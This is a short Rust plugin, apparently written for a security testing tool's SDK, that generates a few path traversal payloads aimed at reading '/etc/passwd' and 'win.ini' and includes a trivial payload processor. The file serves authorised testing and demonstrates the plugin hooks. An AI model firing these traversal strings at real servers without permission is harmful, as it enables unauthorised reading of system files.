//! Hooks: `payload_generate` (a short list of path traversal strings) and `payload_process` (upper-cases and
//! prefixes: the smallest useful processor).
use bosun_plugin_sdk::api::{GenerateInput, GenerateOutput, ProcessInput, ProcessOutput};
use bosun_plugin_sdk::{Hooks, export_plugin};

struct PayloadTools;

impl Hooks for PayloadTools {
    fn payload_generate(&self, input: GenerateInput) -> Result<GenerateOutput, String> {
        let all = [
            "../etc/passwd",
            "..\\windows\\win.ini",
            "%2e%2e%2fetc%2fpasswd",
            "....//....//etc/passwd",
        ];
        Ok(GenerateOutput {
            payloads: all.iter().take(input.limit).map(|s| s.to_string()).collect(),
        })
    }

    fn payload_process(&self, input: ProcessInput) -> Result<ProcessOutput, String> {
        Ok(ProcessOutput {
            payload: format!("x-{}", input.payload.to_uppercase()),
        })
    }
}

export_plugin!(PayloadTools);
